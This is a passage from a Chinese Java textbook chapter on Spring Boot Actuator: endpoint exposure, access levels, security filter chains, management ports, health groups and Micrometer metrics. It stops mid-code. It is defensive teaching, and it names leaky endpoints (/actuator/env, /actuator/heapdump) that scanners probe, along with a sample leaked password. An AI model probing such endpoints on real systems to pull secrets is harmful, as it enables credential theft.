### Spring Boot Actuator 是 Spring Boot 提供的生产级功能模块。“Actuator”原意是机械中的“执行 器”，在这里指一组让你观察和管理运行中应用的 端点（Endpoint）：健康检查、指标、日志级别、配置来 源、线程转储……每个端点都有一个 id，默认通过 HTTP 暴露在 /actuator/{id} 下。

## 54.3.1 引入依赖与第一次访问

**pom.xml（节选）** **XML**

\<dependency\> \<groupId\>org.springframework.boot\</groupId\>

 \<artifactId\>spring-boot-starter-actuator\</artifactId\> \</dependency\>

### 不写任何配置启动本章示例工程，启动日志中有一行（真实输出）：

o.s.b.a.e.web.EndpointLinksResolver : Exposing 1 endpoint beneath base path '/actuator'

### 默认只通过 HTTP 暴露 health 一个端点。作者依次访问几个地址（示例工程已经带有 54.3.5 节的安全配

### 置，所以链接列表要用运维账号访问），真实结果如下：

GET /actuator/health -\> 503 {"status":"DOWN"} GET /actuator/info -\> 404 {"status":404,"code":"RESOURCE\_NOT\_FOUND","message":"资源不存在",...} GET /actuator/env -\> 404（同上）

GET /actuator（运维账号）-\> 200 {"\_links":{"self":{"href":"http://127.0.0.1:18054/actuator","templated":false},

 "health-path":{"href":"http://127.0.0.1:18054/actuator/health/{\*path}","templated":true}, "health":{"href":"http://127.0.0.1:18054/actuator/health","templated":false}}}

### 两个现象值得注意。第一， info 、 env 端点明明存在，却返回 404：没有暴露的端点，在 HTTP 上就等于不

### 存在。第二，健康状态是 DOWN：作者的验证环境没有启动 Redis，而工程引入了 spring-boot-starter- data-redis ，Actuator 自动加入了 Redis 健康检查，它失败拖垮了整体状态；默认不显示细节，所以只看到 一个 DOWN。54.4 节专门处理这个问题。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.3.2 常用端点一览

| **端点 id** | **作用** | **风险** |
| --- | --- | --- |
| health | 健康状态，可按组件、按组查看 | 低（细节需要保护） |
| info | 应用信息：名称、版本、构建时间、Git 提交 | 低 |
| metrics | 按名称查询指标（JSON） | 中 |
| prometheus | 以 Prometheus 文本格式输出全部指标 | 中 |
| loggers | 查看、**修改**日志级别 | 高（可写） |
| env / configprops | 配置属性及其来源 | 高（值默认脱敏） |
| beans / conditions | 所有 Bean / 自动配置条件报告（第 30 章） | 中 |
| mappings | 所有请求映射（第 31 章用它查 404） | 中（暴露接口清单） |
| threaddump | 线程转储，相当于 jstack（第 16 章） | 中 |
| heapdump | 下载堆转储文件 | 极高 |
| shutdown | 关闭应用 | 极高 |
| sbom | 软件物料清单：依赖及版本 | 中（便于攻击者找已知漏洞） |

### 此外还有 scheduledtasks 、 caches 、 httpexchanges （需要提供 HttpExchangeRepository Bean）、

### flyway 等，引入对应功能后才会出现。

### 54.3.3 暴露配置：exposure

### 是否通过 HTTP 暴露，由两个属性控制：

**application.yml** **YAML**

management: endpoints:

 web: exposure:

 include: health,info,metrics,prometheus,loggers _# 白名单_ _# exclude: env,beans # 黑名单，优先级高于 include_ _# base-path: /manage # 默认 /actuator_

### 改完之后，启动日志变为 Exposing 5 endpoints beneath base path '/actuator' 。这一行是排查端点问题的

### 第一手证据。

### include 可以写 "\*" 表示全部。作者把它设为 "\*" 后，日志变为 Exposing 14 endpoints ，链接列表中的

### 端点 id 为（真实输出，去掉了 self 和带参数的模板链接）：

beans prometheus caches health info conditions configprops env loggers threaddump metrics sbom scheduledtasks mappings

| 列表中没有  | heapdump 和 shutdown | ，原因在下一节。 |
| --- | --- | --- |
| **常见错误** | **YAML 中的 \* 没有加引号** |  |
| **错误写法** | ： include: \* |  |

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**后果**：应用直接启动失败（真实输出，节选）：

```
ERROR org.springframework.boot.SpringApplication -- Application run failedwhile scanning an alias
 in 'reader', line 5, column 18:            include: *
                     ^
unexpected character found
```

**原因与正确写法**： \* 在 YAML 中表示“引用一个锚点（alias）”，后面必须跟锚点名称。写成 `include: "*"` 即可；在 `application.properties` 中写

`management.endpoints.web.exposure.include=*` 则不需要引号。

### 54.3.4 访问级别：access

**暴露（exposure）** 决定“通过 HTTP 能不能看见这个端点”；**访问级别（access）** 决定“这个端点允许做 什么”。两者都允许，请求才能成功。访问级别有三种： `none` （完全关闭）、 `read-only` （只允许读操作， 即 GET）、 `unrestricted` （不限制）。

**YAML**

```
management:  endpoint:
    loggers:       
```

| `access:` | `read-only` | _#_  | _只能查看级别，不能修改_ |
| --- | --- | --- | --- |
| `heapdump:` |  |  |  |
| `access:` | `unrestricted` | _#_  | _打开堆转储（请三思）_ |

```
  endpoints:    access:
```

 `max-permitted:` `read-only` _# 全局上限：任何端点都不能超过只读_

Spring Boot 3.5.16 中， `heapdump` 和 `shutdown` 的默认访问级别是 `none` ，其余端点是 `unrestricted` ，所以 `"*"` 也暴露不出它们。作者实测：把 `loggers` 设为 `read-only` 后， `GET /actuator/loggers/...` 正常返回， `POST` 修改级别得到 405；把 `heapdump` 设为 `unrestricted` 后，日志变为 `Exposing 15 endpoints` ，下载到 一个 57,749,403 字节的堆转储文件。

**版本说明** **从 enabled 到 access** Spring Boot 3.4 引入了访问级别，旧写法 `management.endpoint.<id>.enabled=true/false` 已弃用，替 代为 `management.endpoint.<id>.access` ；默认值由 `management.endpoints.access.default` 统一设 置。Spring Boot 3.5 起， `heapdump` 的默认访问级别改为 `none` ，降低误配置导致泄密的可能。网上很 多旧教程仍在写 `management.endpoint.shutdown.enabled=true` ，在 3.5 中它只是一个弃用属性。 Spring Boot 4.1.2 的配置元数据中， `heapdump` 、 `shutdown` 的默认值同样是 `none` 。

**警告** **heapdump 与 env：泄密最常见的入口** 堆转储是 JVM 内存的完整快照，内存里有什么，它就有什么。作者在上面那个 57 MB 的文件中搜索， 数据库密码 `minimall123` 出现在 3 行中，运维账号的密码同样出现了 3 次（只统计行数，没有打印内 容，之后立即删除了文件）。用户的手机号、Token、支付参数也都可能在里面。

`env` 端点默认把所有值显示为 `******` （ `management.endpoint.env.show-values` 默认 `never` ），但只 要有人改成 `always` ，数据库密码、密钥就会以明文出现在一个 HTTP 响应里。公网上有大量扫描程序

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 专门探测 /actuator/env 、 /actuator/heapdump ，暴露管理端点是真实世界中很常见的泄密原因。

## 54.3.5 三道防线：少暴露、要认证、隔离网络

### 第一道：少暴露。只暴露真正需要的端点。MiniMall 只需要 health （探针）、 info （版本）、 prometheus

### （被抓取）、 metrics 与 loggers （运维排查）。

**第二道：要认证**。引入 Spring Security 后，如果你没有定义自己的 SecurityFilterChain ，Spring Boot 的 默认规则只放行 health ，其余端点都要求登录（作者用去掉安全配置的副本实测： /actuator/health 可匿 名访问， /actuator/info 、 /actuator/metrics 返回 401）。可一旦你像第 40、41 章那样定义了自己的过 滤器链，默认规则就不再生效，管理端点必须自己保护。MiniMall 用第 40 章 40.5.4 节的“多条过滤器 链”：

**src/main/java/com/example/minimall/config/SecurityConfig.java** **Java**

@Configuration public class SecurityConfig {

 _/\*\* 第一条链：只管 Actuator 端点（第 40 章 40.5.4 节的多条过滤器链） \*/_ @Bean

 @Order(1) SecurityFilterChain actuatorChain(HttpSecurity http) throws Exception {

 http .securityMatcher(EndpointRequest.toAnyEndpoint())

 .authorizeHttpRequests(auth -\> auth _// 探针与抓取：匿名可访问，但只能看到汇总状态（见 show-details）_ .requestMatchers(EndpointRequest.to(HealthEndpoint.class,

 InfoEndpoint.class)).permitAll() .requestMatchers(EndpointRequest.to("prometheus")).permitAll() _// metrics、loggers 等：只给运维账号_

 .anyRequest().hasRole("ADMIN")) .httpBasic(Customizer.withDefaults())

 .csrf(AbstractHttpConfigurer::disable) _// 供工具调用的 POST /actuator/loggers_ .sessionManagement(s -\> s

 .sessionCreationPolicy(SessionCreationPolicy.STATELESS)); return http.build();

 }

 _/\*\* 第二条链：业务接口。本章示例为了聚焦监控而全部放行，完整的 JWT 配置见第 41 章 \*/_ @Bean

 @Order(2) SecurityFilterChain apiChain(HttpSecurity http) throws Exception {

 http .authorizeHttpRequests(auth -\> auth.anyRequest().permitAll())

 .csrf(AbstractHttpConfigurer::disable) .sessionManagement(s -\> s

 .sessionCreationPolicy(SessionCreationPolicy.STATELESS)); return http.build();

 } }

**EndpointRequest** （ org.springframework.boot.actuate.autoconfigure.security.servlet 包）是 Spring Boot 提供的请求匹配器，按端点 id 而不是按路径匹配。改了 base-path 或管理端口，它依然准确，这 比手写 "/actuator/\*\*" 更可靠。注意 toAnyEndpoint() 只匹配**已暴露**的端点，没有暴露的 /actuator/env 会落到第二条链，最终得到 404。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

- **运维账号**：用 `spring.security.user.*` 配置一个内存用户 `ops` ，角色 `ADMIN` ，密码取环境变量 `ACTUATOR_PASSWORD` （默认值只用于本地开发）。Prometheus 若要带认证抓取，就在它的配置中写 `basic_auth` （54.6.2 节）。
- **关闭 CSRF**： `POST /actuator/loggers` 是给 curl、运维平台调用的，不是浏览器表单，不关闭就会得到 403（54.11 节的调试训练）。

实测结果（真实输出）：匿名访问 `/actuator/metrics` 得到 401；匿名访问 `/actuator/health` 只能看到 `{"status":"DOWN","groups":["liveness","readiness"]}` ，带上运维账号才能看到每个组件；**密码错误时，** **即使是放行的** `/actuator/health` **也返回 401**，因为 Basic 认证过滤器先于授权规则执行，这一点在配置 Prometheus 的认证信息时容易踩坑。

**第三道：隔离网络**。把管理端点放到一个单独的端口上，这个端口只在内网开放，公网的 Nginx（第 52 章） 只代理业务端口：

| `application.yml`**（节选）** |  |  |  | **YAML** |
| --- | --- | --- | --- | --- |
| `server:` |  |  |  |  |
| `port:` `8080` | _#_  | _业务端口：_` Nginx  ` | _只转发它_ |  |

```
management:  server:
```

 `port:` `8081` _# 管理端口：安全组/防火墙只允许内网访问_ ` # address: 127.0.0.1  #  `_只有本机进程需要访问时，可以只监听回环地址_

Nginx

公网用户

443

Prometheus 内网

MiniMall MiniMall 管理端口 8081 业务端口 8080

运维人员 VPN 或跳板机

kubelet 或负载均衡

作者用 18054 作业务端口、28054 作管理端口启动，启动日志出现两行 `Tomcat started on port ...` ，访 问结果如下（真实输出，响应体节选）：

`GET :18054/actuator/health  -> 404`（业务端口上已经没有管理端点） `GET :28054/actuator/health  -> 503 {"status":"DOWN","groups":["liveness","readiness"]}` `GET :28054/actuator/metrics -> 401`（安全规则在管理端口上同样生效）

`GET :18054/readyz           -> 200 {"status":"UP"}`（` 54.4.5  `节：探针在业务端口上的额外地址）

管理端口由一个独立的子应用上下文和独立的 Tomcat 提供。Spring Boot 会把 Spring Security 的过滤器链 桥接过去，所以第二道防线依然有效；但你自己注册的普通 Filter（例如第 36 章的 `TraceIdFilter` ）不会作

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

用在管理端口上，管理端口的请求也**不会**计入 `http.server.requests` 指标。后者通常正是我们想要的：探针 和抓取请求不会混进业务的吞吐量和错误率里。

**最佳实践** **管理端点上线前的安全检查**

1. `exposure.include` 写白名单，绝不在生产环境使用 `"*"` 。
2. `heapdump` 、 `shutdown` 、 `env` 保持关闭；确实需要时在临时窗口中打开，用完立刻关闭。
3. 只有 `health` 允许匿名访问，并保持 `show-details: when-authorized` ；其余端点要求运维角色。本 节示例为了让 Prometheus 免认证抓取，还放行了 `info` 与 `prometheus` ，这依赖第 4 条的内网隔 离；要求更严格时，让 Prometheus 用 `basic_auth` 抓取。
4. 管理端点使用独立端口，只在内网开放；Nginx 不转发 `/actuator` 。
5. 凭据来自环境变量或密钥管理服务，不写进代码仓库（第 43、52 章）。
6. 定期从公网扫描自己的域名，确认 `/actuator/env` 、 `/actuator/heapdump` 返回 404。

**调试训练** **加了 Actuator 依赖，/actuator/metrics 却是 404**

**现象（Symptom）**：引入 `spring-boot-starter-actuator` 后， `/actuator/health` 正

常， `/actuator/metrics` 、 `/actuator/info` 都是 404。

**错误信息（Error Message）**：

`GET /actuator/metrics -> 404` `{"status":404,"code":"RESOURCE_NOT_FOUND","message":"`资源不存在`","path":"/actuator/metrics",...}`

**可能原因（Possible Causes）**：1. 端点没有暴露；2. 属性名写错或写在了没有激活的 profile 文件 里；3. 配置了 `management.server.port` ，端点已经搬到管理端口；4. 修改过 `base-path` ；5. 访问级别 为 `none` ；6. 端点依赖的库不在类路径上（例如 54.6 节的 `prometheus` ）。

**排查过程（Investigation）**：1. 看启动日志中的 `Exposing N endpoint(s) beneath base path` `'...'` ，确认数量和路径。本例是 `Exposing 1 endpoint beneath base path '/actuator'` ，说明只暴露 了默认的 health。2. 搜索 `Tomcat started on port` ，看是否有第二个端口。3. 访问 `/actuator` 链接列 表，它列出了当前真正可用的端点。

**根本原因（Root Cause）**：默认只通过 HTTP 暴露 `health` 。

**修复（Fix）**：

**YAML**

```
management:  endpoints:
    web:
      exposure:
        include: health,info,metrics,prometheus,loggers
```

**预防（Prevention）**：把“启动日志中的端点数量”和“ `/actuator` 链接列表”作为检查管理端点配置 的固定步骤；集成测试中断言需要的端点返回 200、不该暴露的返回 404。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.4 health 详解：指示器、状态与健康组 MUST KNOW

## 54.4.1 显示细节：show-details

### /actuator/health 默认只返回汇总状态。要看到每个组件，设置 management.endpoint.health.show-

### details ：

| **取值** | **含义** |
| --- | --- |
| never （默认） | 任何人都只看到汇总状态 |
| when-authorized | 已认证、且拥有 management.endpoint.health.roles 中任一角色的用户可以看到细节；没有配置 roles时，任何已认证用户都可以 |
| always | 所有人都能看到细节，只适合本地开发 |

### 还有一个 show-components ，只显示每个组件的状态而不显示细节，默认跟随 show-details 。作者临时设为

### always ，在“MySQL、RabbitMQ 正常，Redis 未启动”的环境中得到（真实输出，格式化后，磁盘路径和 异常类的包名已省略；此时还没有加入 54.4.5 节的探针配置，用已经开启探针的配套工程查看，还会多出 livenessState 、 readinessState 两个组件和一个 groups 字段）：

**JSON**

{ "status": "DOWN",

 "components": { "db": { "status": "UP",

 "details": { "database": "MySQL", "validationQuery": "isValid()" } }, "diskSpace": { "status": "UP",

 "details": { "total": 1023013810176, "free": 682511867904, "threshold": 10485760, "path": "...\\\\work\\\\ch54\\\\.",

 "exists": true } }, "paymentChannel": { "status": "UP",

 "details": { "channel": "mockpay", "responseTimeMs": 60 } }, "ping": { "status": "UP" },

 "rabbit": { "status": "UP", "details": { "version": "4.1.8" } }, "redis": { "status": "DOWN", "details": {

 "error": "...RedisConnectionFailureException: Unable to connect to Redis" } }, "ssl": { "status": "UP", "details": { "validChains": \[\], "invalidChains": \[\] } }

 } }

### HTTP 状态码是 503。六个组件 UP、一个 DOWN，整体就是 DOWN。同一时刻，日志中每次检查都会出现

### o.s.b.a.d.r.RedisReactiveHealthIndicator : Redis health check failed 和完整的异常栈。

## 54.4.2 内置健康指示器

### 每个组件背后是一个 健康指示器（HealthIndicator）。Spring Boot 根据类路径和已有的 Bean 自动注册 它们：

| **组件** | **何时出现** | **检查方式** |
| --- | --- | --- |
| db | 存在 DataSource | 从连接池取一个连接，调用 Connection.isValid() |

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

| **组件** | **何时出现** | **检查方式** |
| --- | --- | --- |
| redis | 存在 Redis 连接工厂 | 向 Redis 发命令读取服务器信息 |
| rabbit | 存在 RabbitTemplate | 建立连接，读取服务器版本 |
| diskSpace | 总是 | 当前目录所在磁盘的剩余空间不低于阈值（默认 10 MB） |
| ping | 总是 | 永远 UP，说明应用还能响应请求 |
| ssl | 总是 | 检查已配置证书的有效期 |
| livenessState 、 readinessState | 开启探针后 | 反映 54.2.2 节的两种可用性状态 |

### 引入 MongoDB、Elasticsearch、邮件等功能时，还会自动出现对应的指示器。可以用 management.health.\<

### 名称\>.enabled=false 关闭某一个（例如 management.health.redis.enabled=false ），但这只是让你“看不 见”问题，正确的做法通常是 54.4.5 节的健康组。

### 注意：本工程的 MiniMall 代码一行都没有用到 Redis，只是引入了依赖，Redis 健康检查就出现了。这正是

### 第 44 章 44.15.1 节说的：Lettuce 是懒连接，“应用启动成功”不代表 Redis 可用，要靠健康检查来确认。

## 54.4.3 状态的汇总与 HTTP 状态码

健康状态有四种： UP 、 DOWN 、 OUT\_OF\_SERVICE （主动停止服务，例如正在停机）、 UNKNOWN 。汇总时按严重 程度 DOWN \> OUT\_OF\_SERVICE \> UP \> UNKNOWN 取最严重的一个，再映射成 HTTP 状态码： DOWN 与 OUT\_OF\_SERVICE 为 503，其余为 200。这两个规则分别可以用 management.endpoint.health.status.order 和 management.endpoint.health.status.http-mapping 修改，不过很少需要。

### 单个组件也能单独查询：作者访问 /actuator/health/db 得到 200， /actuator/health/redis 得到 503，响

### 应体就是上面 JSON 中对应的那一段。组件地址同样受 show-details 约束：在 54.4.5 节的最终配置 （ when-authorized ）下，匿名访问 /actuator/health/db 得到 404，要用运维账号。

## 54.4.4 自定义健康指示器：检查支付通道

### MiniMall 依赖第三方支付通道。它不可用时，用户能浏览商品、能下单，只是付不了款。我们希望在健康检 查中看到它的状态：

**src/main/java/com/example/minimall/health/PaymentChannelHealthIndicator.java** **Java**

_/\*\* 检查第三方支付通道是否可达。Bean 名去掉 HealthIndicator 后缀，即组件名 paymentChannel \*/_ @Component

public class PaymentChannelHealthIndicator implements HealthIndicator {

 private final RestClient restClient; private final String healthUrl;

 public PaymentChannelHealthIndicator( @Value("${minimall.payment.health-url}") String healthUrl) {

 SimpleClientHttpRequestFactory factory = new SimpleClientHttpRequestFactory(); factory.setConnectTimeout(Duration.ofSeconds(1)); _// 健康检查必须快速失败_

 factory.setReadTimeout(Duration.ofSeconds(2)); this.restClient = RestClient.builder().requestFactory(factory).build();

 this.healthUrl = healthUrl; }

 @Override public Health health() {

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性 long start = System.nanoTime();

 try { restClient.get().uri(healthUrl).retrieve().toBodilessEntity();

 long costMs = (System.nanoTime() - start) / 1\_000\_000; return Health.up()

 .withDetail("channel", "mockpay") .withDetail("responseTimeMs", costMs)

 .build(); } catch (RestClientException e) {

 return Health.down() .withDetail("channel", "mockpay")

 .withDetail("error", e.getClass().getSimpleName()) _// 不回显内部地址与堆栈_ .build();

 } }

}

| ▪ | **组件名**：Spring Boot 用 Bean 名去掉 HealthIndicator |  后缀作为组件名， |
| --- | --- | --- |
|  | paymentChannelHealthIndicator 就成了 paymentChannel | 。 |
|  | 检查逻辑比较多的情况。 |  |

作者用一个本地的模拟支付服务验证了三种情况（真实输出）：服务正常时 {"status":"UP","details": {"channel":"mockpay","responseTimeMs":2}} ；停掉它后 503 {"status":"DOWN","details": {"channel":"mockpay","error":"ResourceAccessException"}} ；把它改成每次延迟 1.5 秒响应、并设置 management.endpoint.health.logging.slow-indicator-threshold=1s 后，日志出现：

WARN ... o.s.b.a.health.HealthEndpointSupport : Health contributor com.example.minimall.health.PaymentChannelHealthIndicator (paymentChannel) took 1558ms to respond

这个阈值默认是 10 秒，生产环境建议调低到一两秒，让“越来越慢的依赖”尽早暴露出来。

**开发者思维** **支付通道挂了，实例该不该下线？** 如果把 paymentChannel 放进就绪检查，第三方一出故障，**所有**实例的就绪检查同时失败，负载均衡器 把它们全部摘除，用户连商品都浏览不了——一个局部问题被放大成了全站故障，而这并不能让支付通 道恢复。

判断一个依赖该不该进入就绪检查，问两个问题：没有它，这个实例还能做有用的事吗？它的故障是 “这个实例独有的”，还是“所有实例共享的”？共享依赖（数据库、Redis、第三方）的故障会让所有 实例一起下线。MiniMall 的选择是：就绪只看数据库这个硬依赖（没有它什么都做不了，快速返回 503 比让请求挂起更好）；Redis、RabbitMQ、支付通道走降级（第 45、47、57 章），它们的状态只出现 在整体健康和告警中。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

## 54.4.5 健康组：liveness、readiness 与自定义组

### 健康组（Health Group） 是一组指示器的命名子集，有自己的地址 /actuator/health/{组名} ，并且只执行 组内的指示器。MiniMall 的最终配置：

**application.yml（节选）** **YAML**

management: endpoint:

 health: show-details: when-authorized

 roles: ADMIN probes:

 enabled: true _# 开启 liveness、readiness 两个组_ add-additional-paths: true _# 在业务端口上额外提供 /livez、/readyz_

 group: readiness:

 include: readinessState,db _# 能否接流量只看硬依赖_

### 在 Redis 依旧没有启动的环境中（真实输出）：

GET /actuator/health -\> 503 {"status":"DOWN","groups":\["liveness","readiness"\]} GET /actuator/health/liveness -\> 200 {"status":"UP"}

GET /actuator/health/readiness -\> 200 {"status":"UP"} GET /actuator/health/readiness（运维账号）-\> 200

{"status":"UP","components":{"db":{"status":"UP","details":{"database":"MySQL", "validationQuery":"isValid()"}},"readinessState":{"status":"UP"}}}

作者又把数据源指向一个没有监听的端口重新启动：就绪检查变为 503，运维账号看到 "db": {"status":"DOWN","details":{"error":"org.springframework.jdbc.CannotGetJdbcConnectionException: Failed to obtain JDBC Connection"}} ，而存活检查仍是 200——这正是我们想要的：数据库故障让实例暂 停接客，但不会触发重启。

- add-additional-paths: true 让这两个组同时出现在业务端口的 /livez 、 /readyz 上。这样即使管理端 口被防火墙隔离，Kubernetes 或负载均衡器仍能用业务端口探测（54.2.3 节的配置就用了它们）。
- 自定义组同样简单，例如 management.endpoint.health.group.deps.include=redis,rabbit,paymentChannel ，给监控系统一个“外 部依赖总览”的地址。
- 组成员写错会让应用启动失败（真实输出）： Included health contributor 'mysql' in group 'readiness' does not exist ，组件名是 db ，不是 mysql 。
- 一个小细节：没有自定义过的 liveness 组，即使用运维账号访问也只返回 {"status":"UP"} ；自定义过 的 readiness 组则继承端点的 show-details 设置，所以能看到组件。

### 调试训练 Redis 没启动，所有实例都被判为不健康

### 现象（Symptom）：业务接口一切正常，但负载均衡器（或 Compose 的健康检查）把实例标记为不 健康，因为 /actuator/health 一直返回 503。

### 错误信息（Error Message）：

GET /actuator/health -\> 503 {"status":"DOWN"} WARN ... o.s.b.a.d.r.RedisReactiveHealthIndicator : Redis health check failed

org.springframework.data.redis.RedisConnectionFailureException: Unable to connect to Redis

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

**可能原因（Possible Causes）**：1. 数据库连接失败；2. 某个非核心组件（Redis、RabbitMQ、第三 方）为 DOWN；3. 磁盘空间低于阈值。

**排查过程（Investigation）**：1. 用运维账号（或临时的 `show-details: always` ）查看 `components` ， 逐个找出 DOWN 的组件，本例只有 `redis` 。2. 再看日志中的 `health check failed` ，确认是连不上还 是超时。3. 回头检查负载均衡器配置的检查地址：它用的是整体健康 `/actuator/health` 。 **根本原因（Root Cause）**：把“系统有没有任何问题”（整体健康）当成了“这个实例能不能接流量” （就绪）。整体健康默认汇总所有指示器，任何一个依赖出问题都会拉低它。

**修复（Fix）**：开启探针并定义 readiness 组（见上面的配置）；负载均衡器、Kubernetes、Compose 一律改用 `/actuator/health/readiness` （或 `/readyz` ）和 `/actuator/health/liveness` ；整体健康保留 给监控告警使用。

**预防（Prevention）**：上线前做一次“依赖故障演练”：逐个停掉 Redis、RabbitMQ、第三方，观察 就绪检查与业务接口的表现是否符合设计。

**深入原理** **一次健康检查是怎样执行的** 请求 `/actuator/health/readiness` 时， `HealthEndpoint` 先找到 readiness 组，从注册表 （ `HealthContributorRegistry` ，里面是所有 `HealthIndicator` Bean，以组件名为键）中取出组内成 员，**逐个同步调用**它们的 `health()` ，再交给 `StatusAggregator` 按 54.4.3 节的顺序汇总，最后由 `HttpCodeStatusMapper` 映射成状态码。

两个推论：第一，组外的指示器根本不会执行。作者实测，支付通道每次延迟 1.5 秒 时， `/actuator/health/paymentChannel` 耗时 1.73 秒，而 `/actuator/health/readiness` 只用了 0.02 秒。第二，默认没有缓存，每次请求都真的去连一次数据库、Redis。探针频率高、实例多时，检查本身 就是负载，所以指示器要轻量。日志中 Redis 的告警来自 `boundedElastic-1` 线程：类路径上有 Reactor 时（Lettuce 依赖它），Spring Boot 使用响应式版本的 Redis 指示器，在 Reactor 的线程池 中执行，再把结果交回。

**版本说明** **Spring Boot 4 中的健康检查** 按附录 D 的实测： `HealthIndicator` 、 `Health` 从 `org.springframework.boot.actuate.health` 移到了 `org.springframework.boot.health.contributor` （新模块 `spring-boot-health` ），自定义指示器只需 修改 import；54.3.5 节 `SecurityConfig` 用到的 `EndpointRequest` 从

`org.springframework.boot.actuate.autoconfigure.security.servlet` 移到了 `org.springframework.boot.security.autoconfigure.actuate.web.servlet` ， `HealthEndpoint` 移到了 `org.springframework.boot.health.actuate.endpoint` （ `InfoEndpoint` 不变），同样只需修改 import，两条过滤器链的行为不变（见附录 D“Actuator”一节）； `management.*` 配置键不变；4.1.2 的 `/actuator/health` 输出以 `{"components":...` 开头，3.5.16 以 `{"status":...` 开头，解析时不要依 赖字段顺序。此外， `management.endpoint.health.probes.enabled` 的默认值在 4.1.2 中是 `true` ，即不 在 Kubernetes 中也默认开启两个探针组，而 3.5.16 中默认是 `false` ：不写这一项时访问 `/actuator/health/liveness` ，3.5.16 返回 404，4.1.2 返回 200（附录 D 实测）。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 54.5 Metrics 与 Micrometer：给业务装上仪表 MUST KNOW

### 54.5.1 指标是什么

一个 **指标（Metric）** 由三部分组成：**名字**、一组 **标签（Tag，Prometheus 中叫 Label）** 和一个随时间变 化的 **数值**。下面是本章工程 `/actuator/prometheus` 输出中的一行（真实输出）：

```
http_server_requests_seconds_count{method="GET",outcome="SUCCESS",status="200",    uri="/api/products/{id}"} 9
```

它表示：到抓取这一刻为止， `GET /api/products/{id}` 成功返回 200 的请求累计有 9 次（原文是一行；为了 排版，省略了 54.5.2 节介绍的公共标签 `application="minimall"` ，以及 `error` 、 `exception` 两个值为 `none` 的标签）。名字加上一组具体的标签值，唯一确定一条 **时间序列（Time Series）**；监控系统每隔一段时间记 录一次它的值，就得到一条可以画图、可以计算的曲线。把 `status="200"` 换成 `status="404"` ，就是另一条 时间序列。

### 54.5.2 Micrometer：指标界的 SLF4J

第 36 章说过，业务代码面向 SLF4J 写日志，具体由 Logback 输出。**Micrometer** 在指标领域扮演同样的角 色：业务代码只调用 Micrometer 的 API，由不同的 **MeterRegistry（指标注册表）** 实现把数据交给不同的 监控系统。

**业务代码** OrderService、OrderMetrics：只依赖 Micrometer API

Counter、Timer、Gauge、DistributionSummary、 **Micrometer API**

MeterRegistry

PrometheusMeterRegistry、SimpleMeterRegistry 等：决定数据 **MeterRegistry 实现**

怎样存放、怎样命名

**监控后端** Prometheus、Datadog、InfluxDB、云厂商的监控服务

Spring Boot 的自动配置做了三件事：根据类路径选择注册表（有 `micrometer-registry-prometheus` 就用 `PrometheusMeterRegistry` ，什么都没有就退回内存中的 `SimpleMeterRegistry` ）；把 JVM、Tomcat、 HikariCP、Logback、HTTP 请求等内置指标绑定进去；读取 `management.metrics.*` 配置。示例工程设置了 `management.metrics.tags.application: ${spring.application.name}` ，每个指标都会带上 `application="minimall"` 标签，多个应用共用一个 Prometheus 时靠它区分。

### 54.5.3 四种基本指标

**通俗理解** **汽车仪表盘** 里程表只增不减，想知道“这一小时开了多远”，就用两个时刻的读数相减——这是 **Counter**。速度表 和油量表显示的是“此刻”的值，可升可降——这是 **Gauge**。记录每段行程花了多长时间，再统计“多 少比例的行程在 30 分钟以内”——这是 **Timer**。记录每次加了多少升油的分布——这是 **DistributionSummary**。

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

### 回到技术上：选哪种指标，取决于你要回答的问题是“发生了多少次”“现在是多少”“花了多久”， 还是“数量是怎么分布的”。

| **类型** | **是什么** | **MiniMall 中的例子** | **不要用于** |
| --- | --- | --- | --- |
| Counter | 只增不减的累计次数 | 下单成功数、按原因统计的失败数 | 会变小的量 |
| Gauge | 抓取时读取的当前值 | 正在处理的下单请求数、队列长度 | 事件计数 |
| Timer | 次数、总耗时、最大值，可选直方图 | 下单耗时、查询商品耗时 | 非时间的量 |
| DistributionSummary | 非时间值的分布 | 订单金额 | 时间（用 Timer） |

## 54.5.4 MiniMall 的业务指标

### 指标名称、标签和桶边界集中定义在一个类里，业务代码只调用语义化的方法：

**src/main/java/com/example/minimall/metrics/OrderMetrics.java** **Java**

@Component public class OrderMetrics {

 _/\*\* 允许出现在 reason 标签中的值：有限、可枚举 \*/_ private static final List\<ErrorCode\> FAILURE\_REASONS = List.of( ErrorCode.PRODUCT\_NOT\_FOUND, ErrorCode.PRODUCT\_OFF\_SALE, ErrorCode.INSUFFICIENT\_STOCK, ErrorCode.INTERNAL\_ERROR);

| private | final |  MeterRegistry registry; |  |  |  |  |
| --- | --- | --- | --- | --- | --- | --- |
| private | final |  Counter placed; |  |  |  |  |
| private | final | Map\<ErrorCode, Counter\> failed =  | new | EnumMap | \<\>(ErrorCode.class); |  |
| private | final |  Timer successTimer; |  |  |  |  |
| private | final |  Timer failureTimer; |  |  |  |  |
| private | final |  DistributionSummary amount; |  |  |  |  |
| private | final | AtomicInteger inflight = new | AtomicInteger | ();  | _// Gauge_  | _读取的对象_ |
| public | OrderMetrics | (MeterRegistry registry) { |  |  |  |  |

 this.registry = registry;

 this.placed = Counter.builder("minimall.orders.placed") .description("成功创建的订单数")

 .register(registry); for (ErrorCode reason : FAILURE\_REASONS) { _// 预先注册：没有失败时也显示 0_ failed.put(reason, Counter.builder("minimall.orders.failed") .description("下单失败次数，按原因区分") .tag("reason", reason.name())

 .register(registry)); }

 this.successTimer = durationTimer("success"); this.failureTimer = durationTimer("failure"); this.amount = DistributionSummary.builder("minimall.orders.amount") .description("订单金额")

 .baseUnit("yuan") .serviceLevelObjectives(100, 500, 1000, 5000) .register(registry);

 Gauge.builder("minimall.orders.inflight", inflight, AtomicInteger::get) .description("正在处理中的下单请求数") .register(registry);

 }

 private Timer durationTimer(String outcome) { return Timer.builder("minimall.orders.create.duration")

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

